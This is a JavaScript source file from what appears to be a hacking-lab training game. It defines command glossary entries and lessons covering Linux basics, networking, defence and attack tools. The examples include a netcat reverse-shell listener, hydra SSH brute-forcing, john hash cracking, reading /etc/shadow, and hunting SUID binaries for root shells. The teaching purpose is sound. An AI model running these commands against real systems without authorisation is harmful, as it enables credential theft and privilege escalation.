    ssh: c2("Opens a secure terminal on another machine. Everything you type is encrypted on the way. It logs you in with a password or, better, a key.", { see: ["ssh-protocol", "ssh-key", "brute-force"] }),
    scp: c2("Copies files to or from another machine through SSH, so the contents are encrypted on the way.", { see: ["cmd:ssh", "exfiltration"] }),
    nc: c2("Netcat. Opens a plain connection to a port, or listens on one with -l. Useful for testing, and also how a simple reverse shell is caught.", { see: ["port", "reverse-shell", "banner"] }),
    ncat: c2("A newer version of netcat, made by the nmap project.", { same: "nc", u: "ncat HOST PORT", e: ["ncat -lvnp 4444"] }),
    netcat: c2("The full name of nc.", { same: "nc", u: "netcat HOST PORT", e: ["netcat -lvnp 4444"] }),
    tcpdump: c2("Records the packets passing through this machine. With -A it prints their contents, which shows why sending passwords without encryption is dangerous.", { see: ["packet", "sniffing", "encryption"] }),
    tshark: c2("Reads captured traffic and understands what is in it: web requests, DNS questions, conversations. It is Wireshark for the terminal.", { see: ["pcap", "cmd:tcpdump", "packet"] }),
    python3: c2("Runs Python programs. In this lab it is used for its one-line web server, a quick way to hand files to another machine.", { see: ["http", "script"] }),
    python: c2("Another name for Python.", { same: "python3", u: "python -m http.server PORT", e: ["python -m http.server 8000"] }),
    /* attack */
    nmap: c2("Finds out which machines are on a network, which ports they have open and which software answers there. Use -sn to look for machines only and -sV to identify versions. Scan only what you have permission to scan.", { see: ["port-scan", "port", "ping-sweep", "scope"] }),
    gobuster: c2("Guesses page and folder names on a website from a wordlist, to find pages nobody linked to. It is noisy: every wrong guess leaves a 404 in the log.", { see: ["wordlist", "http-status", "reconnaissance"] }),
    hydra: c2("Tries many passwords against a login, over the network. It is loud, because every wrong guess is written to the log of the target.", { see: ["brute-force", "wordlist", "cmd:john"] }),
    john: c2("John the Ripper. Works out passwords from stolen hashes by hashing each guess and comparing. It runs on your own machine, so the target sees nothing.", { see: ["hash", "cracking", "wordlist"] }),
    hashcat: c2("Cracks hashes very fast, usually with a graphics card. You choose the hash type by number: -m 0 is MD5 and -m 1400 is SHA-256.", { see: ["hash", "cracking", "cmd:john"] }),
    hashid: c2("Guesses which type of hash you have from its length and shape. Several types look alike, so treat the answer as a hint.", { see: ["hash", "cmd:hashcat"] }),
    submit: c2("Hands in a flag. This command belongs to Breachpoint and does not exist on real systems.", { see: ["flag"] }),
    answer: c2("Answers a question in a mission step, just like the answer box in the lesson panel. This command belongs to Breachpoint.", { see: ["cmd:submit"] }),
    labcheck: c2("Checks your work in missions where you fix something, and gives you the flag when everything is right. This command belongs to Breachpoint.", { see: ["cmd:submit", "hardening"] }),
    newip: c2("Gives you a different lab address after a defender blocks you. It belongs to Breachpoint, and shows why blocking one address is rarely enough.", { see: ["ip-address", "firewall"] }),
    /* defense */
    ufw: c2("A simple firewall for Linux. Block everything incoming by default, then allow only the ports you need. Allow SSH before you enable it, or you can lock yourself out.", { see: ["firewall", "default-deny", "port"] }),
    "fail2ban-client": c2("Controls fail2ban, a service that reads the logs and blocks an address after too many failed logins.", { see: ["fail2ban", "brute-force", "firewall"] }),
    isolate: c2("Cuts a machine off from the network so an attacker or a virus cannot spread from it. The machine stays on, so you can still investigate. This command belongs to Breachpoint; real teams do the same from their security tools.", { see: ["containment", "incident-response"] }),
    /* crypto */
    base64: c2("Turns any data into plain letters and digits, and back again with -d. It is a way of writing data, not a way of protecting it: anyone can undo it.", { see: ["encoding", "encryption"] }),
    md5sum: c2("Calculates the MD5 fingerprint of a file. MD5 is broken, because two different files can be made to share one fingerprint. Use sha256sum when it matters.", { see: ["hash", "md5", "cmd:sha256sum"] }),
    sha1sum: c2("Calculates the SHA-1 fingerprint of a file. SHA-1 is also considered broken.", { u: "sha1sum file", e: ["sha1sum update.bin"], see: ["hash", "cmd:sha256sum"] }),
    sha256sum: c2("Calculates the SHA-256 fingerprint of a file. If it matches the one the maker published, the file was not changed on the way to you.", { see: ["hash", "integrity"] }),
    sha512sum: c2("The same idea as sha256sum with a longer fingerprint.", { same: "sha256sum", u: "sha512sum file", e: ["sha512sum update.bin"] }),
    openssl: c2("A toolkit for encryption. It can lock files with a password, make keys and inspect the certificates that websites use.", { see: ["encryption", "tls", "certificate"] }),
    /* help */
    man: c2("Opens the manual for a command: what it does, its options and examples. Here you can also just click the command name.", { see: ["cmd:help"] }),
    help: c2("Lists the commands on the machine you are on. Different machines have different tools.", { see: ["cmd:man"] }),
    history: c2("Lists the commands you typed earlier. Investigators read it to see what an intruder did.", { see: ["forensics"] }),
    clear: c2("Wipes the screen. Nothing is deleted; it only tidies the view."),
    exit: c2("Closes the current shell. If you are logged in to another machine or have become root, it takes you one step back.", { see: ["shell", "cmd:ssh"] }),
    logout: c2("Leaves a login session.", { same: "exit", u: "logout", e: ["logout"] }),
    neofetch: c2("Prints a summary of the system next to its logo. Purely for show."),
    fastfetch: c2("A faster take on neofetch.", { same: "neofetch", u: "fastfetch", e: ["fastfetch"] })
  };
  var COMMON_WORDS = new Set("find cut sort who last file type which for while if function help man history clear exit logout host hostname date top kill id head tail less more touch service free strings true false export env uptime isolate submit edit stat groups diff ip w ss su answer arp mtr sh dash cat python bash ping echo".split(" "));
  var opts = (name) => MAN[name]?.o || [];
  var COMMAND_ENTRIES = Object.entries(CMD).map(([name, x]) => {
    const base = x.same && CMD[x.same];
    return {
      id: "cmd:" + name,
      title: name,
      cat: "Commands",
      command: true,
      names: [name],
      text: x.what,
      usage: MAN[name]?.u || x.u,
      examples: (MAN[name]?.e || x.e || []).slice(0, 3),
      options: opts(name),
      see: [...x.same ? ["cmd:" + x.same] : [], ...x.see || base?.see || []].filter((s2) => s2 !== "cmd:" + name)
    };
  });

  // src/glossary/lessons.js
  var L = {};
  var l = (id, how, use = [], watch = "") => {
    L[id] = { how, use, watch };
  };
  var lessons_default = L;
  l("cmd:pwd", 'Your shell is always "standing" in one folder. Commands that take a file name look for it there first. pwd prints that folder as a full path, starting from /, the top of the system.', [["pwd", "where am I?"]], 'If a file "does not exist" although you can see it, you are probably in a different folder. Check with pwd.');
  l("cmd:ls", 'It reads the list of names kept in a folder and prints it. With -l each line gets details. In "-rw-r--r-- 1 learner learner 120 notes.txt" you read, from left to right: permissions, owner, group, size and name.', [["ls", "names only"], ["ls -la ~", "everything in your home folder, hidden files included"], ["ls -l /etc/passwd", "who owns one file, and who may change it"]], "An empty answer does not always mean an empty folder. Try ls -a before you believe it.");
  l("cmd:cd", "It changes the folder your shell stands in. A path that starts with / counts from the top of the system. A path without it counts from where you are now.", [["cd /var/log", "go to an exact place"], ["cd ..", "one folder up"], ["cd ~", "back to your home folder"]], "cd prints nothing when it works. Look at your prompt to see the new folder.");
  l("cmd:cat", 'It opens the file, sends every byte to the screen and stops. The name comes from "concatenate": give it several files and it prints them one after the other.', [["cat /etc/hosts", "read one file"], ["sudo cat /etc/shadow", "read a file only root may open"]], '"Permission denied" means the file exists but you may not read it. Check who may with ls -l.');
  l("cmd:cp", "It reads the first file and writes the same contents to the second place. With several files, or a *, the last word must be a folder.", [["cp notes.txt notes.bak", "keep a copy before you edit"]], "If the target already exists it is replaced without a question.");
  l("cmd:rm", "It removes the name of the file from its folder, and the system may then reuse the space. There is no recycle bin, so a restore is only possible from a backup.", [["rm old.txt", "delete one file"], ["ls /srv/share/*.locked", "check what a * matches before you use it with rm"]], "A * in the wrong place deletes far more than you meant. Run ls with the same pattern first.");
  l("cmd:grep", "It reads the text one line at a time and prints a line only if your pattern occurs in it. That works on a file, or on the output of another command after a | sign.", [['grep "Failed password" /var/log/auth.log', "only the failed logins"], ["grep -c 403 access.log", "count matching lines"], ["ps aux | grep ssh", "search the output of another command"]], "Put quotes around a pattern that contains spaces, or grep takes the second word for a file name.");
  l("cmd:awk", "It splits every line into columns at the spaces and numbers them $1, $2 and so on. The instruction between { } then runs once for each line. A test in front of it, such as $3 == 0, limits it to matching lines.", [["awk '{print $1}' access.log", "the first column: visitor addresses"], ["awk -F: '{print $1,$7}' /etc/passwd", "split on : and print two columns"]], "Use single quotes around the instruction. Inside double quotes the shell would replace $1 itself.");
  l("cmd:sed", 'It runs an edit on every line. The usual one is s/old/new/, which means "substitute". Normally it only prints the result, and with -i it writes the result back to the file.', [["sed 's/yes/no/' settings.conf", "preview: the file does not change"], ["sudo sed -i 's/^PermitRootLogin yes/PermitRootLogin no/' /etc/ssh/sshd_config", "really change a setting"], ["sed -i '/oldname/d' hosts.txt", "delete lines that contain a word"]], "If the old text is not there exactly as written, sed changes nothing and says nothing. Check the file afterwards with grep.");
  l("cmd:sort", "It collects all lines first and then prints them in order. Without -n it compares letter by letter, so 10 comes before 9.", [["sort names.txt", "alphabetical"], ["sort access.log | uniq -c | sort -rn", "the classic: count repeats, most frequent first"]]);
  l("cmd:uniq", "It compares each line with the one just before it and keeps only the first of a run. Repeats that are far apart stay, which is why sort comes first.", [["sort ips.txt | uniq", "each line once"], ["sort ips.txt | uniq -c", "and how often it appeared"]], "Forgetting sort gives wrong counts without any error.");
  l("cmd:wc", "It counts as it reads. The three numbers it prints are lines, words and bytes. With -l you get just the lines.", [["wc -l access.log", "how many requests were logged"], ["grep 404 access.log | wc -l", "how many lines matched"]]);
  l("cmd:xxd", "Every byte is a number from 0 to 255, which fits in two hexadecimal digits. xxd prints those digits, and with -r it goes the other way: digits in, bytes out. So hex that hides text can be turned back into it.", [["xxd notes.txt", "see the bytes of a file"], ["echo 68656c6c6f | xxd -r -p", "hex back to text: hello"]]);
  l("cmd:tee", 'It works like a T-piece in a water pipe: what comes in goes to the screen and into a file as well. It is needed with sudo because in "sudo echo x > file" your own shell opens the file, without root rights. In "| sudo tee file", tee opens it as root.', [['echo "nameserver 10.50.0.53" | sudo tee /etc/resolv.conf', "replace a file that belongs to root"], ['echo "a new line" | sudo tee -a file.conf', "add to the end instead"]], "Without -a the old contents are gone.");
  l("cmd:echo", "It prints its own words. The interesting part is usually the > after it, which sends those words into a file instead of to the screen.", [['echo "admin:HASH" > h.txt', "make a one-line file"], ['echo "more" >> h.txt', "add a line to it"]], "One > replaces the file. Two add to it.");
  l("cmd:id", "Linux knows you by numbers, not by name. id shows your user number (uid) and the groups (gid) you are in. Those numbers decide which files and commands you may use.", [["id", "who am I, and what am I a member of?"]], "uid=0 means root, even if the name next to it is something else.");
  l("cmd:sudo", "The system looks in a rules file, sudoers, for a line that allows you to run this command. If there is one, it asks for your own password (unless the rule says NOPASSWD), runs that single command as root and writes it in the log.", [["sudo -l", "what am I allowed to run?"], ["sudo cat /etc/shadow", "one command as root"]], "Think before you add it. A typing mistake as root can break the whole system.");
  l("cmd:userdel", "It removes the account from /etc/passwd and /etc/shadow. With -r it deletes the home folder too. Programs that the user started keep running until you stop them.", [["sudo userdel -r support", "remove an account and its files"]], "In a real incident, copy the home folder first. It is evidence.");
  l("cmd:top", "It asks the system how much processor time and memory each program uses, and sorts the list so the busiest is on top. The columns that matter are PID (its number), USER (who runs it), %CPU and COMMAND.", [["top", "what is making this machine slow?"]], "High use is not bad by itself. Ask whether the program belongs there, who runs it and which folder it runs from.");
  l("cmd:ps", "The system gives every running program a number, the PID. ps takes a snapshot of that list at this moment. The USER column says who started a program, and COMMAND says exactly how it was started.", [["ps aux", "everything that is running"], ["ps aux | grep python", "only lines with that word"]], "Attackers give their programs harmless names. Look at who runs it and from which folder, not only at the name.");
  l("cmd:usermod", "It changes one line in the files where the system keeps its accounts. With -L it puts a ! in front of the stored password hash, so no password can match any more. The account and its files stay as they are.", [["sudo usermod -L deploy", "lock the password of deploy"], ["sudo usermod -U deploy", "unlock it again"]], "Locking the password does not stop a login with an SSH key, and it does not end a session that is already open.");
  l("cmd:scp", "It logs in over SSH, just like the ssh command, and sends the file through that encrypted connection. You name the source first and the destination second. A path on the other machine is written as user@machine:/path.", [["scp notes.txt ops@web01:/tmp/", "send a file to web01"], ["scp ops@web01:/etc/hosts .", "fetch a file into the current folder"]], "Without the : after the machine name, scp takes it for the name of a local file.");
  l("cmd:kill", `It sends the program a signal that means "please stop". A well-behaved program tidies up and ends. You may stop your own programs, and with sudo anyone's.`, [["ps aux", "find the PID first"], ["sudo kill 4312", "then stop that number"]], "If the program comes back with a new number, something restarts it. Look for a scheduled job or a service.");
  l("cmd:pkill", "It searches the running programs for a name and sends all that match the same stop signal as kill. With -f it searches the full command line, which helps when a program runs from an odd path.", [["sudo pkill nc", "stop programs by name"], ["sudo pkill -u mallory", "stop everything a user runs"]], "It stops every match. Check with ps aux | grep NAME what you are about to hit.");
  l("cmd:ss", "The system keeps a list of all its network connections, and ss prints it. A line with LISTEN is a program waiting for visitors at a port. A line with ESTAB is a conversation going on now, with the other side in the Peer column.", [["ss -tulpn", "which programs are waiting, and at which port?"], ["sudo ss -tnp", "who is connected right now, and through which program?"]], "Without sudo you do not see the names of programs that belong to other users.");
  l("cmd:systemctl", 'A program called systemd starts and watches all services. systemctl gives it orders. "start" acts now, while "enable" means "also after a reboot". They are separate, so a service can be running today and missing tomorrow.', [["systemctl", "list the services"], ["systemctl status ssh", "is it running?"], ["sudo systemctl restart ssh", "read changed settings"]], "Editing a settings file changes nothing until the service restarts.");
  l("cmd:ip", 'It has a part for each layer. "ip link" is the network card, on or off. "ip addr" is the addresses on it. "ip route" is where packets go. "ip neigh" is which MAC address belongs to which nearby IP. Adding set, add, del or replace changes things instead of showing them.', [["ip addr", "my addresses: look for the inet line"], ["ip route", 'the way out: look for "default via"'], ["ip neigh", "the machines I talked to nearby"], ["ip route get 10.10.10.20", "which way would a packet go?"]], "Changes made with ip are gone after a reboot. Permanent settings live in config files.");
  l("cmd:ping", 'It sends a small ICMP message, "echo request", and the other machine sends back "echo reply". The time shown is the trip there and back. If ping works, both directions of the network path work.', [["ping -c 3 web01", "three questions, then stop"], ["ping -c 1 10.10.10.20", "use an address to rule out name problems"]], "No reply does not prove a machine is off. Many firewalls drop ping while web pages still work.");
  l("cmd:arp", "It prints the same neighbour list as ip neigh, in an older layout: each IP address nearby, with the MAC address that answered for it.", [["arp -a", "the whole list"]]);
  l("cmd:ipcalc", "It writes the address as 32 bits and splits it at the prefix. The first part is the network. From there it works out the first address, the last (broadcast) address and how many machines fit in between.", [["ipcalc 192.168.40.0/26", "a quarter of a /24"], ["ipcalc 10.10.10.77/27", "which subnet is this machine in?"]], "Read the Network line, not the address you typed. An address in the middle belongs to the network that starts below it.");
  l("cmd:traceroute", "Every packet carries a counter, the TTL, and each router lowers it by one. At zero the router drops the packet and reports back. traceroute sends packets with TTL 1, then 2, then 3, so each router on the way reveals itself in turn.", [["traceroute www", "one line for each router, then the target"]], "A line with * * * only means that router does not answer. The way may still continue. !N means the router knows no route any further.");
  l("cmd:getent", "Programs do not ask DNS first. They follow a system setting that normally says: look in /etc/hosts, then ask DNS. getent hosts takes exactly that road, while dig skips the file and asks DNS directly.", [["getent hosts shop.tayri.lab", "what a browser on this machine would get"], ["dig +short shop.tayri.lab", "what DNS says"]], "If the two answers differ, look for an old line in /etc/hosts.");
  l("cmd:dig", "It sends one question to a DNS server and prints the reply as it came. A question has a name and a record type; if you leave the type out, it asks for A, the address. With @ you choose which server to ask.", [["dig shop.tayri.lab", "name to address"], ["dig tayri.lab MX", "which servers take the mail"], ["dig -x 10.10.10.20", "address back to name"], ["dig +short shop.tayri.lab", "only the answer"]], "Read the ANSWER section. The rest is about the question itself.");
  l("cmd:curl", "It does what a browser does, minus the drawing: it opens a connection, sends a request and prints the reply. That makes it good for testing, because you control every part of the request and see the raw answer.", [["curl http://shop.tayri.lab/", "fetch a page"], ["curl -i http://shop.tayri.lab/", "with the headers and the status code"], ['curl -d "user=nora&pass=x" http://shop.tayri.lab/login', "send a form"]], "Put quotes around an address that contains & or ?. The shell gives those characters a meaning of its own.");
  l("cmd:ssh", "Your machine and the server first agree on a secret key, so the rest is encrypted. Next the server proves who it is. Then you prove who you are, with a password or a private key. After that you have a shell on the other machine, and your prompt shows its name.", [["ssh deploy@web01", "log in as deploy on web01"], ["ssh -i backup_key backup@files01", "log in with a key file"], ["exit", "come back"]], "Always look at the prompt before you type. Many mistakes are made on the wrong machine.");
  l("cmd:nc", "It opens a bare connection and passes text through it, with no rules of its own. As a client it connects to a port and shows what comes back. With -l it turns round and waits for somebody to connect to you.", [["nc -zv web01 22", "is this door open?"], ["nc web01 22", "connect and read the banner"], ["nc -lvnp 4444", "wait for a connection"]], '"Refused" and no answer are different. Refused means the machine is there but the port is closed. Silence points to a firewall.');
  l("cmd:tcpdump", "It asks the network card for a copy of every packet and prints one line for each: time, sender > receiver, and flags. The number after the last dot of an address is the port. A filter at the end keeps only the packets you want.", [["sudo tcpdump -n -c 10 host 10.10.10.20", "ten packets to or from one machine"], ["sudo tcpdump -n -A -c 5 port 80", "web traffic, with the text inside"], ["tcpdump -n -r capture.pcap", "read a saved capture"]], "Start it before you cause the traffic. It cannot show packets that have already gone by.");
  l("cmd:tshark", "It understands hundreds of protocols, so it can take a packet apart into named fields, such as ip.src or http.request.uri. -Y keeps the packets you want, and -T fields with -e prints only the columns you name. Wireshark is the same tool with windows.", [["tshark -r office.pcap -q -z conv,ip", "who talked to whom"], ["tshark -r office.pcap -Y 'http.request'", "only the web requests"], ["tshark -r office.pcap -Y 'dns' -T fields -e ip.src -e dns.qry.name", "who asked for which name"]], 'Its filters look different from those of tcpdump. tcpdump says "host 10.0.0.5", tshark says ip.addr == 10.0.0.5.');
  l("cmd:nmap", 'For a normal scan it tries to connect to many ports and sorts them by the reply: "yes" is open, "no" is closed, silence is filtered. With -sV it then talks to each open port to learn which program is there. With -sn it skips ports and only checks which machines answer.', [["nmap -sn 10.10.10.0/24", "which machines are there?"], ["nmap web01", "which common ports are open?"], ["nmap -sV web01", "which software runs there?"], ["nmap -p- web01", "every port, also the unusual ones"]], "By default it tries only the 1000 most common ports. A service on a strange port stays hidden until you add -p-. And scan only what you have permission to scan.");
  l("cmd:gobuster", "It reads a wordlist and asks the web server for each word as if it were a page: /admin, /backup, /test. The status code gives the answer. 404 means nothing is there, while 200, 301 or 403 means something is.", [["gobuster dir -u http://shop.tayri.lab -w /usr/share/wordlists/dirs.txt", "look for hidden pages"]], "It only finds what is in the list. A 403 is a find as well: the page exists, but you may not see it.");
  l("cmd:hydra", "It opens many logins side by side and tries one password from the list in each. The server checks every guess like a normal login, so the speed depends on the server, and every failure is logged there.", [["hydra -l deploy -P /usr/share/wordlists/common.txt ssh://web01", "one user name, many passwords"]], "It is slow and loud compared with cracking a hash. Rate limits, bans or key-only login stop it completely.");
  l("cmd:john", "A hash cannot be turned back, but anyone can hash a guess. john takes each word from the list, hashes it in the same way and compares. When the two hashes match, that word is the password.", [["john --format=raw-md5 --wordlist=/usr/share/wordlists/common.txt h.txt", "try a list on MD5 hashes"], ["john --show h.txt", "see what is already cracked"]], "If nothing is found, the password is not in the list, or you chose the wrong format.");
  l("cmd:submit", "It compares what you typed with the flags hidden in this mission. A correct one completes the step.", [["submit FLAG{...}", "paste the whole flag, braces included"]]);
  l("cmd:answer", "Some mission steps ask a question. This command hands in your answer from the terminal, exactly like the answer box in the lesson panel.", [["answer 10.10.10.20", "answer the open question"]]);
  l("cmd:labcheck", "It looks at the real state of the machines in the mission: settings, firewall rules, running programs. For each requirement it says whether it is met. When all are, it gives you the flag.", [["labcheck", "what is still open?"]], "It checks the result, not the road. There is often more than one right way to fix something.");
  l("cmd:ufw", 'It keeps an ordered list of rules. For each new connection it reads them from top to bottom, and the first rule that fits decides. If none fits, the default applies. "ufw route" rules are for traffic that passes through the machine to somewhere else.', [["sudo ufw status numbered", "read the rules, with their numbers"], ["sudo ufw default deny incoming", "close everything not listed"], ["sudo ufw allow from 10.10.14.0/24 to any port 22", "open one port for one network"]], 'A new rule goes to the bottom, where an older rule may already have decided. Use "insert 1" to put it on top, or delete the old rule.');
  l("cmd:fail2ban-client", 'It talks to the fail2ban service that runs in the background. Each "jail" watches one log. "status sshd" shows how many failed logins that jail counted and which addresses are banned now.', [["sudo fail2ban-client status sshd", "who is banned?"]]);
  l("cmd:isolate", "It tells the network to stop carrying traffic to and from one machine. The machine stays switched on, so its memory, with traces of the attack, is kept.", [["sudo isolate ws07", "cut a machine off"], ["sudo isolate ws07 off", "let it back"]], "Isolate the source of the trouble first, then look at the victims.");
  l("cmd:base64", "It takes three bytes at a time and writes them as four characters chosen from A to Z, a to z, 0 to 9, + and /. A = at the end fills up the last group. Nothing is secret about the table, so anyone can go back.", [["echo hello | base64", "encode"], ["base64 -d note.b64", "decode"]], "Text that ends in = or == is often base64. Try decoding it before you think of cracking.");
  l("cmd:sha256sum", "It runs the whole file through SHA-256 and prints 64 hexadecimal digits. Change one letter in the file and the digits are completely different. With -c it does this for a list of files and compares each with the fingerprint in the list.", [["sha256sum report.txt", "fingerprint of one file"], ["sha256sum -c SHA256SUMS", "check many files: OK or FAILED"]], "It only helps if the list comes from a trusted place. Someone who can change the file may be able to change a list lying next to it.");
  l("cmd:openssl", 'With "enc" it encrypts a file. Your passphrase is turned into a key by PBKDF2, thousands of rounds of hashing that make guessing slow. AES then scrambles the file with that key. Decrypting runs the same steps the other way, so all options must match and -d is added.', [["openssl enc -aes-256-cbc -pbkdf2 -a -in secret.txt -out secret.enc", "lock a file"], ["openssl enc -d -aes-256-cbc -pbkdf2 -a -in secret.enc", "unlock it"]], '"bad decrypt" means a wrong passphrase, or options that differ from those used to encrypt.');
  l("cmd:bash", "It shows a prompt, reads a line, finds the program you named, runs it and waits for the next line. It can also read its lines from a file, and that is all a script is. Started as root, it is a root shell.", [["bash scan.sh", "run a script"], ["bash -p", "keep rights borrowed through SUID"]]);
  l("cmd:find", 'It walks through a folder and everything below it, and tests each file against your conditions. Those that pass are printed, or handed to a program with -exec. That program runs with the rights of find, so "sudo find" can start anything as root.', [['find / -name "*.bak" 2>/dev/null', "forgotten backup files"], ["find / -perm -4000 2>/dev/null", "programs with the SUID bit"]], 'Searching from / prints many "Permission denied" lines. 2>/dev/null hides them.');
  l("cmd:chmod", "Every file has three sets of rights: owner, group, everybody else. In each set read counts 4, write 2 and run 1, and you add them up. So 640 is 4+2 for the owner, 4 for the group and 0 for others.", [["chmod 600 backup_key", "only the owner can read and write"], ["chmod +x scan.sh", "let a script be run"], ["ls -l backup_key", "check the result"]], "777 makes an error go away by letting everybody change the file. It is almost never the right answer.");
  l("terminal", "You type a line and press Enter, the shell runs it, and the result appears below. Nearly every command has the same shape: a name, options that start with -, and then what to work on.", [["ls -l /etc", "name, option, target"], ["help", "every command on this machine"]]);
  l("shell", "It splits your line at the spaces, expands signs such as * and ~, finds the program and starts it. Every shell belongs to a user, and everything you start from it has the rights of that user.", [["whoami", "whose shell is this?"]]);
  l("prompt", "In [ learner@tayri ~ ]$ you read the user, then the machine, then the folder. After ssh the machine name changes, and after becoming root the $ turns into #.", [["ssh deploy@web01", "watch the prompt change"]], "Read it before every dangerous command.");
  l("path", "Folders are nested, and / separates the levels. /var/log/auth.log means: start at the top, go into var, then log, and take the file auth.log. A path without the first / starts in the folder you are in. One dot is this folder and two dots are the one above.", [["cd /var/log", "an absolute path"], ["cat ../notes.txt", "a relative path, starting one folder up"]]);
  l("home-folder", "Each person gets a folder under /home, and root has /root. Your settings, keys and command history are kept there, mostly in hidden files. That makes home folders the first place an attacker looks.", [["ls -la ~", "what is in mine?"], ["cat ~/.ssh/authorized_keys", "which keys may log in as me"]]);
  l("hidden-file", "The dot is only an agreement: ls and file managers skip such names. Settings files use it so they do not clutter your folder. Attackers use it for the same reason, to stay out of sight.", [["ls -la", "show them"], ["cat ~/.secret", "they open like any other file"]]);
  l("flag", "Each flag is planted somewhere you can reach only after solving the step: in a file only root may read, or on a page behind a login. Reading it is the proof.", [["submit FLAG{...}", "hand it in, braces included"]]);
  l("ctf", "There are two common kinds. In one you solve separate puzzles for points. In the other, teams defend their own machines and attack those of others. TAyriBox free-play is a small version of the first kind.");
  l("root", "File permissions do not apply to root, whose user number is 0. That is needed to install software and change settings. It also means that whoever becomes root controls the machine completely, logs included.", [["id", "uid=0 is root"], ["sudo cat /etc/shadow", "one command as root"]], "Do daily work as a normal user and use sudo for single commands. Then a mistake stays small.");
  l("uid", "The system stores the number, not the name, with every file and program. /etc/passwd links the two: its third column is the UID. People usually start at 1000, and lower numbers are for services.", [["awk -F: '$3 == 0 {print $1}' /etc/passwd", "who has number 0? Only root should"], ["id deploy", "the number of one user"]]);
  l("account", "Each account is one line in /etc/passwd: name, number, home folder and shell. A shell of /usr/sbin/nologin means nobody can log in with it, which is normal for service accounts. A line ending in /bin/bash can be a real person.", [["cat /etc/passwd", "all accounts"], ["last", "who logged in recently"]]);
  l("service-account", "The program runs under this account, so it can open only what the account may open. If the web server is broken into, the attacker is www-data and not root, and needs a second step to go further.", [["ps aux", "the first column shows who runs what"]]);
  l("group", "A file belongs to one user and one group, and the group has its own set of rights. Put people in a group and give the group access, and you do not have to repeat it for each person. Being in the sudo group usually means being able to become root.", [["id", "my groups"], ["groups deploy", "the groups of someone else"]]);
  l("permissions", 'ls -l shows ten characters, such as -rw-r-----. The first is the type (d for a folder). Then come three groups of three: owner, group, everybody else. r is read, w is write (change), x is run, and - means "not allowed".', [["ls -l shared", "read the rights"], ["chmod 640 file.txt", "owner reads and writes, group reads, others nothing"], ["chmod 600 backup_key", "private: the owner only"]], "Look at the last three characters first. A w there means anybody on the machine can change the file.");
  l("suid", "Normally a program has the rights of the person who starts it. With the SUID bit it has the rights of the file owner. passwd needs this, because it must write to a file only root may change. In ls -l you see an s where the x of the owner would be.", [["ls -l /tmp", "look for an s, as in -rwsr-xr-x"], ["find / -perm -4000 2>/dev/null", "list all SUID programs"]], "A copy of bash with this bit and owner root is an instant root shell. Finding one on a server means somebody was there.");
  l("process", "When you start a program, the system loads it into memory, gives it a number and notes who started it. Ask three things about one you do not know: who runs it, from which folder, and which network connections it has.", [["ps aux", "everything that is running"], ["top", "the busiest first"], ["sudo ss -tnp", "which of them talk to the network"]], "Real services live in folders like /usr/sbin. A program running from /tmp or a hidden folder deserves suspicion.");
  l("pid", "Numbers are handed out in rising order and used only while the program runs. Start the same program again and it gets a new one.", [["ps aux", "the PID is in the second column"], ["sudo kill 4312", "stop that one"]], "Look the number up right before you use it. An old one may belong to something else by now.");
  l("service", "It starts with the machine, runs without a window and listens at a port or waits for work. systemd starts it, restarts it if needed and keeps its log.", [["systemctl", "which services exist, and are they active?"], ["ss -tulpn", "which ones listen on the network?"], ["sudo systemctl restart nginx", "make one read its settings again"]]);
  l("config-file", "Most are plain text under /etc, with one setting per line. A # at the start turns a line into a comment that the program ignores. The program reads the file when it starts.", [["sudo cat /etc/ssh/sshd_config", "read one"], ["sudo nano /etc/shop/shop.conf", "change one"], ["sudo systemctl restart nginx", "make the change count"]], "Settings files often contain passwords. If others can read the file, they can read the password too.");
  l("log", "Each event becomes one line with the time, the machine, the program and what happened. Login attempts go to /var/log/auth.log, and web servers keep an access log. A single line says little. Patterns, such as thirty failures in one minute, tell the story.", [["sudo tail -20 /var/log/auth.log", "the newest logins"], ['grep "Failed password" /var/log/auth.log', "only the failures"]], "An attacker with root can delete logs on that machine. That is why companies send a copy elsewhere.");
  l("pipe", "Both commands run at the same time. What the first would print on the screen goes into the second as its input. Read a long line from left to right, one step at a time.", [["awk '{print $1}' access.log | sort | uniq -c | sort -rn", "take column 1, put equal lines together, count them, biggest first"]], "Build it up piece by piece, and look at the output before you add the next |.");
  l("redirect-output", "A program has two outputs: number 1 for results and number 2 for errors. > catches the first. 2> catches the second. /dev/null is a bin that swallows everything sent to it.", [["ls -l > list.txt", "save the result"], ['echo "one more" >> list.txt', "add a line"], ['find / -name "*.bak" 2>/dev/null', "throw the errors away"]], "A single > empties the file first, even if the command then fails.");
  l("regex", 'Ordinary letters stand for themselves and some signs have a meaning. ^ is the start of a line, $ the end, . any one character, * "any number of the thing before", and [0-9] any digit.', [['grep "^root" /etc/passwd', "lines that start with root"], ['grep -o "from [0-9.]*" /var/log/auth.log', '"from" and the address behind it']]);
  l("script", "The first line, such as #!/bin/bash, says which program should read the rest. The file needs the x permission to be started by name. It runs with the rights of whoever starts it.", [["cat /opt/backup/backup.sh", "read before you run"], ["bash scan.sh", "run it"]], "If root runs a script, only root should be able to change it.");
  l("cron", 'A service wakes up every minute and checks its lists. Each line in /etc/cron.d has five time fields (minute, hour, day, month, weekday), then the user, then the command. "*/5 * * * * root /opt/backup.sh" means every five minutes, as root.', [["cat /etc/cron.d/*", "the jobs of the system"], ["sudo crontab -l", "the jobs of root"], ["ls -l /opt/backup", "who can change the scripts they run?"]], "Two questions matter: who runs the job, and who can change the file it runs?");
  l("environment-variable", "The shell keeps a list of names and values and gives a copy to every program it starts. You read one by putting $ in front of the name.", [["env", "the whole list"], ["echo $HOME", "one value"]], "Other programs you start can read them, so they are a poor place for passwords.");
  l("path-variable", "It is a row of folders with : in between. When you type nmap, the shell looks in each folder in turn and starts the first nmap it finds.", [["echo $PATH", "the folders, in order"], ["which nmap", "which one is used"]], "If an attacker can put a fake program in an earlier folder, yours is never reached.");
  l("kernel", "Programs cannot touch the disk or the network themselves. They ask the kernel, which checks the rights and does it. A hole in the kernel is serious, because it sits above all permissions.", [["uname -a", "which version is running?"]]);
  l("etc-passwd", "One line per account, with seven parts split by colons: name, x (the hash has moved to /etc/shadow), user number, group number, description, home folder and shell.", [["cat /etc/passwd", "read it"], ["awk -F: '{print $1,$7}' /etc/passwd", "names and shells only"]], "Attackers read it for user names. Real people usually have a folder in /home and a shell such as /bin/bash.");
  l("etc-shadow", "Each line holds the hash of a password, with a mark in front that names the method: $6$ is SHA-512 and $y$ is yescrypt. When you log in, the system hashes what you typed and compares.", [["ls -l /etc/shadow", "who may read it?"], ["sudo cat /etc/shadow", "look inside, as root"]], "A copy of this file lets someone guess passwords at home, without a single line in your logs.");
